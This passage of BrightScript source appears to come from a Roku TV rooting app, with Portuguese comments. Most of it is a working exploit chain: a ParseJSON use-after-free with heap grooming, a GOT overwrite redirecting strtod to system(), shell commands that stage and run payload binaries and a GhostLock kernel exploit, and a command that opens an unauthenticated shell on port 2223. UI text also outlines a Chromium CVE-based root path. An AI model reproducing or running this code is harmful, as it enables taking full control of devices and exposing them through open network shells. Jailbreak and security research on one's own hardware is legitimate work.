    lb = m.top.findNode("instLog")
    if lb <> invalid then lb.text = t
end sub

sub enterManagerMode()
    m.mode = "manager"
    m.view = "home"
    m.zone = "nav"
    m.top.findNode("navBg").visible = true
    m.top.findNode("navGroup").visible = true
    m.top.findNode("navFoot").visible = true
    m.top.findNode("instLog").visible = false
    m.top.findNode("instLogBg").visible = false
    m.rows = []
    showView("home")
    updateFocusVisual()
end sub

sub enterInstallerMode()
    m.mode = "installer"
    m.view = "installer"
    m.zone = "content"
    m.sel = 0
    m.scroll = 0
    m.top.findNode("navBg").visible = false
    m.top.findNode("navGroup").visible = false
    m.top.findNode("navFoot").visible = false
    m.top.findNode("tiles").visible = false
    m.top.findNode("instLog").visible = true
    m.top.findNode("instLogBg").visible = true
    renderInstallerView()
    updateFocusVisual()
end sub

sub bridgeMarkerPrep()
    ok = WriteAsciiFile("tmp:/miragem_bridge.txt", "MIRAGEM")
end sub

function bridgePrefix() as String
    return "d=$(ls -dt /tmp/plugin/*/tmp:/miragem_bridge.txt 2>/dev/null | head -n 1); d=${d%/miragem_bridge.txt}; "
end function

function copyPayloadCmd() as String
    return bridgePrefix() + "p=${d%/tmp:}; mkdir -p /tmp/appx; cp -f $p/pkg:/bin/* /tmp/appx/ 2>/dev/null; chmod 755 /tmp/appx/gx_bind_soft /tmp/appx/rootagent_clean /tmp/appx/srpatch /tmp/appx/sroot_tool /tmp/appx/u501sh /tmp/appx/after_root.sh 2>/dev/null; echo COPY_OK > $d/copy.log"
end function

function verifyKernelCmd() as String
    return bridgePrefix() + "{ echo ID=$(id 2>&1); echo UNAME=$(uname -a 2>&1); echo PLID=$(cat /etc/BUILD_PLID 2>/dev/null); echo BUILD=$(cat /etc/build-info 2>/dev/null); echo VERSION=$(head -n 1 /proc/version 2>/dev/null); echo MAPS; cat /proc/$PPID/maps 2>&1 | head -n 40; } > $d/kernel.txt 2>&1"
end function

function ghostLaunchCmd() as String
    ' O subshell fecha todos os fds 0..127 e chama setsid; o gx_bind_soft esc
    ' faz fork e o pai retorna na hora, deixando o filho (~20s de GhostLock)
    ' em sessao/pgid proprios. Assim o Val(cmd) retorna rapido (sem timeout do
    ' SceneGraph) e o app restaura o GOT e vai pollando o after_root.sh.
    return "( cd /; i=0; while [ $i -lt 128 ]; do eval ""exec $i>&-""; i=$((i+1)); done; exec /bin/busybox setsid /tmp/appx/gx_bind_soft esc )"
end function

function pollAfterRootCmd() as String
    return bridgePrefix() + "cat /tmp/appx/after.log 2>/dev/null > $d/after.log; echo '--- rootagent ---' >> $d/after.log; cat /tmp/appx/rootagent.log 2>/dev/null >> $d/after.log; echo '--- gx ---' >> $d/after.log; cat /tmp/appx/gx.log 2>/dev/null >> $d/after.log"
end function

function startU501Cmd() as String
    return bridgePrefix() + "/bin/busybox killall u501sh 2>/dev/null; sleep 0.2; ( /bin/busybox setsid /tmp/appx/u501sh 2223 >/dev/null 2>&1 </dev/null & ); echo U501SH_STARTED > $d/u501.log"
end function

function runValCmd(cmd as String) as Integer
    if not m.installer.gotOverwritten then return -1
    r = Val(cmd)
    return 0
end function

function prepareParseJsonExploit(tgt as Object) as Boolean
    print "MIRAGEM: pj read hex"
    hex = ReadAsciiFile("pkg:/parsejson_payload.hex")
    if hex = invalid or hex = "" then
        instLogLine("payload pkg:/parsejson_payload.hex ausente")
        return false
    end if
    print "MIRAGEM: pj hex len="; Len(hex)
    ba = CreateObject("roByteArray")
    ba.FromHexString(hex)
    src = ba.ToAsciiString()
    print "MIRAGEM: pj src len="; Len(src)
    ' Normaliza o heap do processo: segura 4096 strings unicas de 30 bytes
    ' (objetos+dados no size class 0x28) para drenar fastbins/smallbins antes
    ' do ParseJSON. Assim o roString vazio (X) e a tabela hash calloc(0x3000)
    ' ficam adjacentes no topo (lock +40 = 0), como no harness/BRSLab.
    hold = []
    pad = "PPPPPPPPPPPPPPPPPPPPPPPPPPPPPP"
    for i = 0 to 4095
        tag = "H" + Right("0000" + Str(i).Trim(), 4)
        hold.Push(Left(pad, 30 - Len(tag)) + tag)
    end for
    m.installer.hold = hold
    print "MIRAGEM: pj prehold="; hold.Count()
    j = ParseJSON(src)
    print "MIRAGEM: pj parsed j="; type(j)
    if j = invalid then
        instLogLine("ParseJSON retornou invalid")
        return false
    end if
    v = j["a"]
    print "MIRAGEM: pj v type="; type(v)
    if v = invalid then
        instLogLine("objeto fake invalido")
        return false
    end if
    m.installer.fakeJ = j
    m.installer.fakeV = v
    x = Val("1")
    print "MIRAGEM: pj val ok"
    lb = tgt["libbrightscript"]
    idx = getInt(lb, "idx_dw")
    idxb = getInt(lb, "idx_byte")
    lc = tgt["libc"]
    delta = hexToInt(getStr(lc, "system_minus_strtod"))
    print "MIRAGEM: pj calling GetSignedLong idx="; idx
    strtod = v.GetSignedLong(idx)
    print "MIRAGEM: strtod GOT="; strtod; " idx="; idx; " delta="; delta
    if strtod < &h10000000 or (strtod and &hfff) <> &he1d then
        instLogLine("GOT strtod inesperada: " + Str(strtod).Trim() + " (build/libc nao confere); abortando sem escrever GOT")
        m.installer.fakeJ = invalid
        m.installer.fakeV = invalid
        return false
    end if
    sysaddr = strtod + delta
    if sysaddr <= strtod then
        instLogLine("endereco system invalido; abortando")
        m.installer.fakeJ = invalid
        m.installer.fakeV = invalid
        return false
    end if
    m.installer.origStrtod = strtod
    m.installer.sysAddr = sysaddr
    m.installer.idxByte = idxb
    m.installer.gotOverwritten = false
    return true
end function

sub applySysGot()
    v = m.installer.fakeV
    if v = invalid then return
    a = m.installer.sysAddr
    idxb = m.installer.idxByte
    v.SetEntry(idxb, a and 255)
    v.SetEntry(idxb + 1, (a >> 8) and 255)
    v.SetEntry(idxb + 2, (a >> 16) and 255)
    v.SetEntry(idxb + 3, (a >> 24) and 255)
    m.installer.gotOverwritten = true
end sub

sub restoreGot(keepFake as Boolean)
    if m.installer.gotOverwritten then
        v = m.installer.fakeV
        if v <> invalid then
            a = m.installer.origStrtod
            idxb = m.installer.idxByte
            v.SetEntry(idxb, a and 255)
            v.SetEntry(idxb + 1, (a >> 8) and 255)
            v.SetEntry(idxb + 2, (a >> 16) and 255)
            v.SetEntry(idxb + 3, (a >> 24) and 255)
        end if
        m.installer.gotOverwritten = false
        print "MIRAGEM: GOT strtod restaurada"
    end if
    if not keepFake then
        m.installer.fakeV = invalid
        m.installer.fakeJ = invalid
    end if
end sub

sub startFallback(reason as String)
    m.installer.stage = "fallback"
    m.installer.fallbackMsg = reason
    print "MIRAGEM: fallback uid501: "; reason
    instLogLine("")
    instLogLine("FALLBACK: " + reason)
    instLogLine("GhostLock NAO foi executado. Shell uid501 na porta 2223 (u501sh).")
    instLogLine("PC: python3 tools/fallback_kernel.py --host " + m.tvIp + " --port 2223")
    instLogLine("Coleta uname, /proc/version, /etc/BUILD_PLID, /etc/build-info, maps, libs legiveis;")
    instLogLine("testa /proc/kcore, /dev/mtd*, /boot e gera rascunho de alvo. Para o kernel, prefira o update.roku da propria TV (docs/PORTING.md/KERNELS.md).")
    instLogLine("O shell uid501 fica ativo enquanto este app estiver aberto.")
    renderInstallerView()
    updateFocusVisual()
end sub

sub startParseJsonInstall()
    info = getDeviceInfo()
    m.installer.deviceInfo = info.model + " · OS " + info.os + " build " + info.build
    tgt = findParseJsonTarget(info)
    m.installer.discOk = false
    m.installer.discSummary = ""
    dynOk = dynPrepareParseJson()
    if not dynOk and tgt <> invalid then
        print "MIRAGEM: dynamic discovery falhou; tentando fallback tabela "; getStr(tgt, "id")
        m.installer.fakeV = invalid
        m.installer.fakeJ = invalid
        if prepareParseJsonExploit(tgt) then
            dynOk = true
            m.installer.discSummary = "Fallback tabela brightscript_targets.json: " + getStr(tgt, "id")
            print "MIRAGEM: usando fallback de tabela target="; getStr(tgt, "id")
        end if
    end if
    if not dynOk then
        m.installer.stage = "unsupported"
        resetInstallerLog()
        instLogLine("Descoberta dinamica falhou / alvo nao suportado: " + m.installer.deviceInfo)
        if m.installer.discSummary <> "" then instLogLine(m.installer.discSummary)
        instLogLine("Nada foi escrito na GOT/kernel; ParseJSON UAF bloqueado por seguranca.")
        instLogLine("Use o metodo Ginga ou verifique os logs MIRAGEM: dyn ... (estruturas/classes/ELF nao reconhecidas).")
        renderInstallerView()
        updateFocusVisual()
        return
    end if
    if tgt = invalid then tgt = { id: "runtime-dynamic" }
    m.installer.target = tgt
    m.installer.stage = "running"
    m.installer.phase = "prepare"
    resetInstallerLog()
    instLogLine("Iniciando metodo ParseJSON UAF (descoberta dinamica em runtime)...")
    instLogLine("Alvo: " + getStr(tgt, "id") + " (" + m.installer.deviceInfo + ")")
    if m.installer.discSummary <> "" then instLogLine("Discovery: " + m.installer.discSummary)
    renderInstallerView()
    updateFocusVisual()
    print "MIRAGEM: installer ParseJSON start target="; getStr(tgt, "id")
    bridgeMarkerPrep()
    instLogLine("ParseJSON UAF OK: fake roByteArray + GOT strtod -> system (uid501)")
    ' GOT normal aqui; montamos cada comando e so trocamos o GOT ao redor do Val(cmd).
    ccmd = copyPayloadCmd()
    applySysGot()
    runValCmd(ccmd)
    restoreGot(true)
    cl = ReadAsciiFile("tmp:/copy.log")
    if cl = invalid then cl = "(sem copy.log)"
    instLogLine("Payloads em /tmp/appx: " + clip(cl, 120))
    vcmd = verifyKernelCmd()
    applySysGot()
    runValCmd(vcmd)
    restoreGot(true)
    ktxt = ReadAsciiFile("tmp:/kernel.txt")
    if ktxt = invalid then ktxt = ""
    m.installer.kernelText = ktxt
    info2 = getDeviceInfo()
    instLogLine("Info coletada via uid501:")
    instLogLine(clip(ktxt, 480))
    kt = findKernelTarget(ktxt, info2)
    if m.debugForceKernelUnsupported then kt = invalid
    if kt = invalid then
        ucmd = startU501Cmd()
        applySysGot()
        runValCmd(ucmd)
        restoreGot(false)
        startFallback("kernel/build desconhecido em kernels.json; GhostLock NAO executado.")
        return
    end if
    if m.debugSkipGhostlock then
        ucmd = startU501Cmd()
        applySysGot()
        runValCmd(ucmd)
        restoreGot(false)
        startFallback("debugSkipGhostlock ativo: GhostLock NAO executado (teste uid501).")
        return
    end if
    m.installer.kernelTarget = kt
    instLogLine("Kernel suportado: " + getStr(kt, "id") + " -> GhostLock (gx_bind_soft esc)")
    gcmd = ghostLaunchCmd()
    applySysGot()
    runValCmd(gcmd)
    restoreGot(true)
    instLogLine("GhostLock lancado; aguardando rootagent + after_root.sh...")
    m.installer.phase = "wait_root"
    m.installer.waitTicks = 0
    m.installer.timeoutTicks = 0
    renderInstallerView()
    updateFocusVisual()
end sub

sub installerWaitTick()
    m.installer.waitTicks = m.installer.waitTicks + 1
    if m.installer.waitTicks < 2 then return
    m.installer.waitTicks = 0
    m.installer.timeoutTicks = m.installer.timeoutTicks + 1
    if m.installer.fakeV <> invalid then
        pcmd = pollAfterRootCmd()
        applySysGot()
        runValCmd(pcmd)
        restoreGot(true)
    end if
    txt = ReadAsciiFile("tmp:/after.log")
    if txt = invalid then txt = ""
    m.installer.kernelText = txt
    m.installer.logText = tailText(txt, 2500)
    lb = m.top.findNode("instLog")
    if lb <> invalid then lb.text = m.installer.logText
    if Instr(1, txt, "DONE") > 0 then
        print "MIRAGEM: after_root DONE; GOT restaurada; abrindo manager"
        restoreGot(false)
        m.installer.stage = "done"
        enterManagerMode()
        return
    end if
    if m.installer.timeoutTicks > 75 then
        restoreGot(false)
        m.installer.stage = "error"
        m.installer.logText = tailText(txt + Chr(10) + "Timeout aguardando rootagent/after_root.sh (60s).", 2500)
        lb = m.top.findNode("instLog")
        if lb <> invalid then lb.text = m.installer.logText
        renderInstallerView()
        updateFocusVisual()
    end if
end sub

sub renderInstallerView()
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.top.findNode("instLog").visible = true
    m.top.findNode("instLogBg").visible = true
    m.rows = []
    st = m.installer.stage
    info = getDeviceInfo()
    tgt = findParseJsonTarget(info)
    if st = "checking" then
        setViewHeader("MIRAGEM", "Verificando root...", "Consultando o gerenciador local (8090)")
        m.rows.Push(mkRow("Verificando se a TV ja tem root", "GET http://127.0.0.1:8090/api/status", "", "", invalid, "0x4B3A55FF"))
        resetInstallerLog()
        instLogLine("Verificando root/manager em 127.0.0.1:8090...")
        m.top.findNode("footer").text = "Miragem " + m.appVersion + " · verificando estado de root"
    else if st = "menu" then
        setViewHeader("MIRAGEM · INSTALADOR", "Instalar root nesta TV", "TV sem root: escolha o metodo de instalacao")
        if tgt <> invalid then
            pjAct = "Iniciar"
            pjSub = "descoberta dinamica em runtime -> RCE uid501 -> GhostLock -> superroot -> manager/SSH · tabela opcional " + getStr(tgt, "id")
            m.rows.Push(mkRow("ParseJSON UAF (app dev, sem Ginga)", pjSub, pjAct, "inst_start_pj", invalid, "0x2F7D5BFF"))
        else
            pjSub = "sem tabela para " + info.os + " build " + info.build + " · descoberta dinamica de classe/ELF/GOT/libc em runtime"
            m.rows.Push(mkRow("ParseJSON UAF (app dev, sem Ginga)", pjSub, "Iniciar", "inst_start_pj", invalid, "0xB8860BFF"))
        end if
        m.rows.Push(mkRow("Metodo Ginga (instalador existente)", "Ginga/DTV Play + Chromium/CVE + PC (start_servers/auto_root); sem dev mode", "Ver guia", "inst_show_ginga", invalid, "0x4B3A55FF"))
        m.rows.Push(mkRow("TV / compatibilidade", "modelo " + info.model + " · OS " + info.os + " build " + info.build + " · kernel conferido via shell uid501", "", "", invalid, "0x4B3A55FF"))
        resetInstallerLog()
        instLogLine("Escolha o metodo. Ambos convergem para root+superroot+manager (8090)/SSH(22)/shell 2222.")
        instLogLine("ParseJSON UAF: sem Ginga; precisa de dev mode/sideload neste app; descobre classe/ELF/GOT/libc em runtime (tabela opcional).")
        ecpTxt = "nao"
        if info.ecp then ecpTxt = "sim"
        instLogLine("TV: modelo=" + info.model + " modelNumber=" + info.modelNumber + " modelName=" + info.modelName + " OS=" + info.os + " build=" + info.build + " buildNumber=" + info.buildNumber + " ecp=" + ecpTxt)
        if tgt <> invalid then
            instLogLine("Tabela opcional com alvo conhecido: " + getStr(tgt, "id") + " (" + info.os + " build " + info.build + "); discovery dinamica sera usada primeiro.")
        else
            instLogLine("Sem alvo em brightscript_targets.json para " + info.os + " build " + info.build + "; ParseJSON UAF usara descoberta dinamica em runtime.")
        end if
        instLogLine("Ginga: requer Ginga/DTV Play (ISDB-Tb) + PC com servidores; nao precisa de dev mode.")
        m.top.findNode("footer").text = "Instalador · ParseJSON UAF (app dev) ou Ginga (fluxo existente) · root/superroot por sessao"
    else if st = "ginga" then
        setViewHeader("MIRAGEM · INSTALADOR · GINGA", "Metodo Ginga (fluxo existente)", "Instalador Ginga/DTV Play + PC; este app detecta o root e abre o manager")
        m.rows.Push(mkRow("Ja iniciei o instalador Ginga — verificar root", "checa 8090/root agora e a cada ~2s", "Verificar", "inst_check_root", invalid, "0x2F7D5BFF"))
        m.rows.Push(mkRow("Voltar aos metodos", "ParseJSON UAF ou Ginga", "Voltar", "inst_menu", invalid, "0x4B3A55FF"))
        resetInstallerLog()
        instLogLine("Metodo Ginga (100% preservado no repo; sem mudancas no fluxo existente):")
        instLogLine("1) PC: ROKU_TARGET=h536x-15.0.4.5537 ROKU_PC_IP=<ip-do-pc> ROKU_HOST=" + m.tvIp + " bash tools/start_servers.sh")
        instLogLine("2) TV: use o app Ginga/DTV Play (Antena TV -> Carregamento rapido, pacote USB do site) ou abra /installer no navegador.")
        instLogLine("3) O instalador Ginga roda Chromium 104 + CVE-2023-3079 -> agente uid500 -> gx_bind.rld esc -> shell root 2222.")
        instLogLine("4) auto_root.py/install_manager.sh sobem manager 8090, superroot e SSH 22 (ou use --bootstrap).")
        instLogLine("5) Quando GET 8090/api/status responder root:true, este app entra no manager automaticamente.")
        instLogLine("Obs.: nao requer dev mode; requer Ginga/ISDB-Tb e PC na mesma rede (47127/47140/47190/47192/47193).")
        m.top.findNode("footer").text = "Ginga: guide + polling de root · manager 8090"
    else if st = "running" then
        setViewHeader("MIRAGEM · INSTALADOR", "Instalando (ParseJSON UAF)", "Nao saia do app durante a instalacao")
        if m.installer.phase = "wait_root" then
            m.rows.Push(mkRow("Aguardando rootagent / superroot / manager", "log em tempo real de /tmp/appx/after.log", "", "", invalid, "0xB8860BFF"))
        else
            m.rows.Push(mkRow("Preparando ParseJSON UAF / shell uid501", "payloads -> /tmp/appx -> verificacao do alvo", "", "", invalid, "0xB8860BFF"))
        end if
        m.top.findNode("footer").text = "ParseJSON UAF em andamento · uid501 -> GhostLock -> superroot -> manager"
    else if st = "fallback" then
        setViewHeader("MIRAGEM · INSTALADOR", "Fallback uid501 (sem GhostLock)", "Kernel/build fora de kernels.json: GhostLock bloqueado")
        m.rows.Push(mkRow("Shell uid501 ativo na porta 2223", "PC: python3 tools/fallback_kernel.py --host " + m.tvIp + " --port 2223", "Verificar root", "inst_check_root", invalid, "0x2F7D5BFF"))
        m.rows.Push(mkRow("Voltar aos metodos", "ParseJSON UAF / guia Ginga", "Voltar", "inst_menu", invalid, "0x4B3A55FF"))
        m.top.findNode("footer").text = "Fallback uid501 2223 · sem GhostLock · colete kernel/update.roku e portar em docs/PORTING.md"
    else if st = "unsupported" then
        setViewHeader("MIRAGEM · INSTALADOR", "ParseJSON UAF bloqueado", "Sem alvo compativel (tabela + discovery high3)")
        m.rows.Push(mkRow("Usar metodo Ginga", "instalador existente (Ginga/DTV Play + PC)", "Ver guia", "inst_show_ginga", invalid, "0x4B3A55FF"))
        m.rows.Push(mkRow("Voltar aos metodos", "ParseJSON UAF / Ginga", "Voltar", "inst_menu", invalid, "0x4B3A55FF"))
        m.top.findNode("footer").text = "Sem alvo ParseJSON para " + info.os + " build " + info.build + " · nada foi executado"
    else if st = "error" then
        setViewHeader("MIRAGEM · INSTALADOR", "Instalacao nao confirmada", "Veja o log; verifique se o root subiu antes de repetir")
        m.rows.Push(mkRow("Verificar root agora", "GET 8090/api/status; se root:true abre o manager", "Verificar", "inst_check_root", invalid, "0x2F7D5BFF"))
        m.rows.Push(mkRow("Voltar aos metodos", "ParseJSON UAF / Ginga", "Voltar", "inst_menu", invalid, "0xA3505FFF"))
        m.top.findNode("footer").text = "Erro/timeout no instalador · root/superroot sao por sessao"
    end if
    renderRows(3)
    lb = m.top.findNode("instLog")
    if lb <> invalid then lb.text = m.installer.logText
end sub

sub installCheckRootAction()
    instLogLine("Verificando root em 127.0.0.1:8090/api/status...")
    lb = m.top.findNode("instLog")
    if lb <> invalid then lb.text = m.installer.logText
    queueRootCheck()
end sub

' ---------------------------------------------------------------- keys

function onKeyEvent(key as String, press as Boolean) as Boolean
    if not press then return false
    if m.kbDialog <> invalid then
        if key = "back" then
            closeKeyboardCancel()
            return true
        end if
        return false
    end if

    if m.modalOpen then
        if key = "OK" or key = "back" then
            closeModal()
        end if
        return true
    end if

    if m.view = "installer" then
        if key = "replay" then
            if m.installer.stage <> "running" then installCheckRootAction()
            return true
        end if
        if key = "back" then
            if m.installer.stage = "running" then return true
            if m.installer.stage <> "menu" then
                m.installer.stage = "menu"
                m.sel = 0
                m.scroll = 0
                renderInstallerView()
                updateFocusVisual()
                return true
            end if
            return false
        end if
        if key = "left" or key = "right" then return true
        if key = "up" then
            if m.sel > 0 then
                m.sel = m.sel - 1
                renderRows(3)
                updateFocusVisual()
            end if
            return true
        else if key = "down" then
            if m.sel < m.rows.Count() - 1 then
                m.sel = m.sel + 1
                renderRows(3)
                updateFocusVisual()
            end if
            return true
        else if key = "OK" then
            activateRow(m.sel)
            return true
        end if
        return false
    end if

    if key = "replay" then
        refreshCurrent()
        return true
    end if

    if key = "back" then
        if m.kbDialog <> invalid then return false
        if m.view = "logs" then
            gotoView("system")
            return true
        end if
        if m.zone = "content" then
            m.zone = "nav"
            updateFocusVisual()
            return true
        end if
        if m.view <> "home" then
            m.navIndex = 0
            gotoView("home")
            return true
        end if
        return false
    end if

    if m.zone = "nav" then
        if key = "up" then
            if m.navIndex > 0 then
                m.navIndex = m.navIndex - 1
                setViewFromNav()
            end if
            return true
        else if key = "down" then
            if m.navIndex < m.nav.Count() - 1 then
                m.navIndex = m.navIndex + 1
                setViewFromNav()
            end if
            return true
        else if key = "right" or key = "OK" then
            if m.rows.Count() > 0 then
                m.zone = "content"
                m.sel = 0
                m.scroll = 0
                renderRows(currentMaxRows())
                updateFocusVisual()
            end if
            return true
        end if
    else
        if key = "up" then
            if m.sel > 0 then
                m.sel = m.sel - 1
                renderRows(currentMaxRows())
                updateFocusVisual()
            end if
            return true
        else if key = "down" then
            if m.sel < m.rows.Count() - 1 then
                m.sel = m.sel + 1
                renderRows(currentMaxRows())
                updateFocusVisual()
            end if
            return true
        else if key = "left" then
            m.zone = "nav"
            updateFocusVisual()
            return true
        else if key = "right" then
            return true
        else if key = "OK" then
            activateRow(m.sel)
            return true
        end if
    end if
    return false
end function
